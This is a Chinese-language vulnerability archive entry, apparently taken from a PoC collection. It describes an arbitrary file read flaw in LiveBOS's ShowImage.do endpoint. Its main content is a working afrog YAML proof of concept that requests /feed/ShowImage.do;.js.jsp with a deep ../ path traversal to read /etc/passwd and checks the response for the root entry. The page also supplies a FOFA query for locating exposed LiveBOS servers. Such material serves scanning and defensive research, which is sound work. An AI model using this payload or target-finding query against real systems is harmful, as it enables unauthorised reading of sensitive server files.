---
title: 'livebos-showimage-fileread: LiveBOS ShowImage.do 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: LiveBOS ShowImage
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/livebos-showimage-fileread.yaml
biupoc_url: https://poc.biu.life/ti/_95Q_y71jK07wpk2jKizxwdgh4HUG3W2efFd70Hj31qyViDQIhSvVaMY3S-UbODsOVHUvIYes6ug62cOVoFAzVnBavQKgdUdn1d6bYPoS6lnGjVJ3wvlNs2jsjGOTnw
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/LiveBOS-ShowImage.do-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/3478
- https://www.ddpoc.com/poc/DVB-2023-4949.html
- https://github.com/projectdiscovery/nuclei-templates/issues/8448
- https://cn-sec.com/archives/1961404.html
- https://github.com/Threekiii/Awesome-POC
- https://peiqi.wgpsec.org/dynamic/
---

# livebos-showimage-fileread: LiveBOS ShowImage.do 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_95Q_y71jK07wpk2jKizxwdgh4HUG3W2efFd70Hj31qyViDQIhSvVaMY3S-UbODsOVHUvIYes6ug62cOVoFAzVnBavQKgdUdn1d6bYPoS6lnGjVJ3wvlNs2jsjGOTnw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：LiveBOS ShowImage
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

LiveBOS ShowImage.do 接口存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器中的敏感文件fofa: app="LiveBOS-框架"

## PoC

```yaml
id: livebos-showimage-fileread

info:
  name: LiveBOS ShowImage.do 任意文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    LiveBOS ShowImage.do 接口存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器中的敏感文件
    fofa: app="LiveBOS-框架"
  tags: livebos,fileread
  created: 2023/09/05

rules:
  r0:
    request:
      method: GET
      path: /feed/ShowImage.do;.js.jsp?type=&imgName=../../../../../../../../../../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_livebos-showimage-fileread-livebos-showimage-do-任意文件读取漏洞.yaml`](../../pocs/2025/2025_livebos-showimage-fileread-livebos-showimage-do-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/livebos-showimage-fileread.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/LiveBOS-ShowImage.do-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/3478
- https://www.ddpoc.com/poc/DVB-2023-4949.html
- https://github.com/projectdiscovery/nuclei-templates/issues/8448
- https://cn-sec.com/archives/1961404.html
- https://github.com/Threekiii/Awesome-POC
- https://peiqi.wgpsec.org/dynamic/
